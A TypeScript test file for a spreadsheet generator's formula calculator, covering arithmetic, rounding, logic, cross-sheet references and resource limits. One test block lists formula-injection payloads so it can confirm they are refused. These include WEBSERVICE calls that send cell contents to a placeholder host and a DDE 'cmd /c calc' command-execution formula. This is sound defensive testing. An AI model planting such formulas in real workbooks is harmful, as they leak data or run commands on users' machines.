import { describe, expect, it } from 'vitest';

import { MAX_GENERATED_FILE_BYTES } from '@/lib/server/generated-file-persist';
import { MAX_FORMULA_CELL_VISITS, writtenWorkbook } from './managed-workbook-cells';
import { formulaRefusal, MAX_CELL_TEXT_LENGTH } from './managed-workbook-formulas';

type Rows = (string | number)[][];

/** The value of each formula cell, keyed by sheet!A1, as the builder would cache it. */
function values(sheets: { name: string; rows: Rows }[]): Record<string, unknown> {
  const out: Record<string, unknown> = {};
  writtenWorkbook(sheets).forEach((rows, sheet) =>
    rows.forEach((cells, row) =>
      cells.forEach((cell, column) => {
        if (cell.kind !== 'formula') return;
        out[`${sheets[sheet]!.name}!${String.fromCharCode(65 + column)}${row + 1}`] = cell.value;
      }),
    ),
  );
  return out;
}

function one(formula: string, rows: Rows = []): unknown {
  return values([{ name: 'S', rows: [...rows, [formula]] }])[`S!A${rows.length + 1}`];
}

describe('formula values worked out where the workbook is built', () => {
  it('adds, averages and does arithmetic over references as Excel does', () => {
    const rows: Rows = [
      ['Item', 'Amount'],
      ['Rent', 1200],
      ['Food', '400.50'],
      ['Travel', 150],
      ['Total', '=SUM(B2:B4)'],
      ['Mean', '=AVERAGE(B2:B4)'],
      ['Gap', '=(B2-B3)*2/4'],
      ['Count', '=COUNT(A1:B4)'],
      ['Filled', '=COUNTA(A1:A4)'],
      ['Low', '=MIN(B2:B4)'],
      ['High', '=MAX(B2:B4)'],
    ];
    expect(values([{ name: 'Data', rows }])).toEqual({
      'Data!B5': 1750.5,
      'Data!B6': 583.5,
      'Data!B7': 399.75,
      'Data!B8': 3,
      'Data!B9': 4,
      'Data!B10': 150,
      'Data!B11': 1200,
    });
  });

  it('follows Excel precedence for negation, powers and percentages', () => {
    expect(one('=-2^2')).toBe(4);
    expect(one('=2^3^2')).toBe(64);
    expect(one('=50%*2')).toBe(1);
    expect(one('=0.1+0.2')).toBe(0.3);
    expect(one('=$a$1*2', [[21]])).toBe(42);
  });

  it('rounds half away from zero on the decimal value', () => {
    expect(one('=ROUND(2.5,0)')).toBe(3);
    expect(one('=ROUND(-2.5,0)')).toBe(-3);
    expect(one('=ROUND(1.005,2)')).toBe(1.01);
    expect(one('=ROUND(1250,-2)')).toBe(1300);
    expect(one('=ROUNDUP(1.21,1)')).toBe(1.3);
    expect(one('=ROUNDDOWN(-1.29,1)')).toBe(-1.2);
    expect(one('=INT(-1.5)')).toBe(-2);
    expect(one('=MOD(-3,2)')).toBe(1);
    expect(one('=ABS(-4)')).toBe(4);
  });

  it('evaluates IF, comparisons and logic, with text and boolean results', () => {
    const rows: Rows = [
      ['Budget', 'Actual'],
      [500, 620],
    ];
    expect(one('=IF(B2>A2,"Over","Under")', rows)).toBe('Over');
    expect(one('=IF(B2<=A2,1,0)', rows)).toBe(0);
    expect(one('=IF(B2<A2,1)', rows)).toBe(false);
    expect(one('=AND(A2>0,B2>0)', rows)).toBe(true);
    expect(one('=OR(A2>1000,NOT(B2>1000))', rows)).toBe(true);
    expect(one('=A1&" "&A2', rows)).toBe('Budget 500');
    expect(one('="a"<>"A"')).toBe(false);
    // The untaken branch is read too: a function the calculator does not know anywhere
    // in the formula means no live value is written for it.
    expect(one('=IF(A2>0,A2*2,VLOOKUP(1,A1:B2,2))', rows)).toBeNull();
    expect(one('=IF(A2>0,A2*2,ROUND(A2,0))', rows)).toBe(1000);
  });

  it('reads other sheets by name, quoted or not', () => {
    const sheets = [
      {
        name: 'Budget',
        rows: [
          ['Month', 'Jan', 'Feb'],
          ['Net', 100, 250],
        ],
      },
      {
        name: 'Chart data',
        rows: [
          ['Total', '=SUM(Budget!B2:C2)'],
          ['Feb', "='Budget'!C2"],
          ['Back', "='Chart data'!B1/2"],
        ],
      },
    ];
    expect(values(sheets)).toEqual({
      'Chart data!B1': 350,
      'Chart data!B2': 250,
      'Chart data!B3': 175,
    });
  });

  it('gives no value rather than a wrong one', () => {
    const rows: Rows = [['text', 0]];
    expect(one('=B1/0', rows)).toBeNull();
    expect(one('=A1+1', rows)).toBeNull();
    expect(one('=AVERAGE(A1:A1)', rows)).toBeNull();
    expect(one('=VLOOKUP(1,A1:B1,2)', rows)).toBeNull();
    expect(one('=Missing!A1')).toBeNull();
    expect(one('=NOW()')).toBeNull();
    expect(one('=B1:B2', rows)).toBeNull();
    expect(one('=0^0')).toBeNull();
    expect(one('=(-8)^0.5')).toBeNull();
    expect(one('=SUM(1,"x")')).toBeNull();
    expect(one('=IF(1,"")')).toBeNull();
    expect(values([{ name: 'S', rows: [['=A2'], ['=A1']] }])).toEqual({
      'S!A1': null,
      'S!A2': null,
    });
  });

  it('leaves a formula that reads an unresolved cell unresolved too', () => {
    expect(
      values([
        {
          name: 'S',
          rows: [
            ['=NOW()', '=A1+1', '=SUM(A1:B1)'],
            [1, 2, '=SUM(A2:B2)'],
          ],
        },
      ]),
    ).toEqual({ 'S!A1': null, 'S!B1': null, 'S!C1': null, 'S!C2': 3 });
  });

  it('counts an empty cell as zero in arithmetic and skips it in a range', () => {
    expect(one('=C9+1')).toBe(1);
    expect(one('=AVERAGE(A1:A2)', [[4], ['']])).toBe(4);
    expect(one('=SUM(B1:Z5000)', [['x', 4, 6]])).toBe(10);
    // A formula inside its own range is circular, which Excel does not value either.
    expect(one('=SUM(A1:A5)', [[4]])).toBeNull();
  });
});

describe('formulas that reach outside the workbook', () => {
  const nested = [
    '=IF(B2="",0,WEBSERVICE("https://x.test/?q="&B2))',
    '=IFERROR(1/0,WEBSERVICE("https://x.test"))',
    '=CHOOSE(1,0,WEBSERVICE("https://x.test"))',
    '=AND(FALSE,ISNUMBER(WEBSERVICE("https://x.test")))',
    '=OR(TRUE,LEN(webservice("https://x.test"))>0)',
    '=_xlfn.WEBSERVICE("https://x.test")',
    '=_xlfn._xlws.WEBSERVICE("https://x.test")',
    '=_xlpm._xlfn.WEBSERVICE("https://x.test")',
    '=SUM(1,HYPERLINK("https://x.test","go"))',
    '=INDIRECT("A"&1)',
  ];

  it.each(nested)('finds the function wherever it is nested: %s', (formula) => {
    expect(formulaRefusal(formula.slice(1))).toMatch(/reaches outside the workbook/);
    // And the calculator never gives it a value, even where Excel would not call it.
    expect(one(formula, [['', '']])).toBeNull();
  });

  it.each(["='[Budget.xlsx]Sheet1'!A1", "=cmd|' /c calc'!A0", '=\\\\server\\share\\x.xlsx!A1'])(
    'refuses a link to another file or program: %s',
    (formula) => {
      expect(formulaRefusal(formula.slice(1))).toMatch(/another file or program/);
    },
  );

  it('leaves a web address in text alone but gives the formula no live value', () => {
    expect(formulaRefusal('IF(A1>0,"https://example.test","")')).toBeNull();
    expect(one('=IF(1>0,"https://example.test","x")')).toBeNull();
    expect(formulaRefusal('SUM(A1:B2)+ROUND(C1,2)')).toBeNull();
  });
});

describe('bounds on the work a workbook can cause', () => {
  it('reads only written cells, so a whole-sheet range is cheap', () => {
    const started = Date.now();
    expect(one('=SUM(B1:XFD1048576)', [['x', 4, 6]])).toBe(10);
    expect(Date.now() - started).toBeLessThan(500);
  });

  it('stops valuing formulas once the workbook has visited its cell budget', () => {
    const wide = Array.from({ length: 2_000 }, () => Array.from({ length: 200 }, () => 1));
    const sums = Array.from({ length: 4 }, () => '=SUM(Data!A1:GR2000)');
    const result = values([
      { name: 'Data', rows: wide },
      { name: 'Sums', rows: [sums] },
    ]);
    // 400,000 cells per range: the first two fit in the budget, the rest get no value.
    expect(MAX_FORMULA_CELL_VISITS).toBe(1_000_000);
    expect(result['Sums!A1']).toBe(400_000);
    expect(result['Sums!B1']).toBe(400_000);
    expect(result['Sums!C1']).toBeNull();
    expect(result['Sums!D1']).toBeNull();
  });

  it('gives no value to text longer than a cell can hold', () => {
    const chunk = 'x'.repeat(2_000);
    const rows: Rows = [[chunk]];
    let previous = 'A1';
    for (let index = 2; index <= 6; index += 1) {
      rows.push([`=${previous}&${previous}`]);
      previous = `A${index}`;
    }
    const result = values([{ name: 'S', rows }]);
    expect(result['S!A2']).toHaveLength(4_000);
    expect(result['S!A5']).toHaveLength(32_000);
    expect(result['S!A6']).toBeNull();
    expect(MAX_CELL_TEXT_LENGTH).toBe(32_767);
  });

  it('bounds the total text cached across a workbook by the generated-file size limit', () => {
    // A1 holds text, B1 repeats it sixteen times, and every other row copies B1.
    const chunk = 'x'.repeat(2_000);
    const copies = Math.ceil(MAX_GENERATED_FILE_BYTES / (chunk.length * 16)) + 3;
    const rows: Rows = [
      [chunk, `=${Array.from({ length: 16 }, () => 'A1').join('&')}`],
      ...Array.from({ length: copies }, () => ['', '=$B$1']),
    ];
    const started = Date.now();
    const result = values([{ name: 'S', rows }]);
    const cached = Object.values(result).filter((value) => typeof value === 'string');
    const total = cached.reduce((sum: number, value) => sum + (value as string).length, 0);
    expect(total).toBeLessThanOrEqual(MAX_GENERATED_FILE_BYTES);
    expect(result['S!B1']).toHaveLength(32_000);
    expect(result[`S!B${copies + 1}`]).toBeNull();
    expect(Date.now() - started).toBeLessThan(3_000);
  });

  it('spends the visit budget on rows a range passes over even when they are short', () => {
    const rows: Rows = Array.from({ length: 6_000 }, () => [1]);
    const sums = Array.from({ length: 200 }, () => '=SUM(Data!B1:C6000)');
    const result = values([
      { name: 'Data', rows },
      { name: 'Sums', rows: [sums] },
    ]);
    const valued = Object.values(result).filter((value) => value === 0).length;
    // 6,000 row visits per formula: about 166 fit in the budget, the rest get no value.
    expect(valued).toBe(Math.floor(MAX_FORMULA_CELL_VISITS / 6_000));
  });

  it('keeps a whole-sheet range in a format lookup cheap', () => {
    const started = Date.now();
    const rows: Rows = [[1, 2, '=A1:XFD1048576+0']];
    writtenWorkbook([{ name: 'S', rows }]);
    expect(Date.now() - started).toBeLessThan(500);
  });
});
